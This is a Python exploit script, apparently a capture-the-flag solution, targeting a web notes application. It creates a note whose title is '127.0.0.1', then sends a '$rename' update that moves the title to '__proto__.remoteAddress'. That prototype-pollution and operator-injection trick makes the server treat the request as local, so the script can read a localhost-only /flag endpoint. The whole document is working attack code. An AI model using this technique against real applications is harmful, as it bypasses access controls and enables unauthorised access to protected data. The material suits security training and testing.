#!/usr/bin/env python3

import sys
import requests

if len(sys.argv) != 2:
    print(f"Usage: {sys.argv[0]} http://TARGET")
    sys.exit(1)

base_url = sys.argv[1].rstrip("/")
session = requests.Session()

# Create a note whose title becomes the polluted value.
create_response = session.post(
    f"{base_url}/create",
    json={
        "title": "127.0.0.1",
        "content": "prototype pollution"
    },
    timeout=10
)
create_response.raise_for_status()

note = create_response.json()
note_id = note["_id"]
print(f"[+] Created note: {note_id}")

# Rename title to __proto__.remoteAddress.
update_response = session.post(
    f"{base_url}/update",
    json={
        "noteId": note_id,
        "$rename": {
            "title": "__proto__.remoteAddress"
        }
    },
    timeout=10
)

print(f"[*] Update status: {update_response.status_code}")
print(f"[*] Update response: {update_response.text}")

# Attempt to access localhost-only endpoint.
flag_response = session.get(f"{base_url}/flag", timeout=10)

print(f"[*] Flag status: {flag_response.status_code}")
print(f"[+] Response: {flag_response.text}")
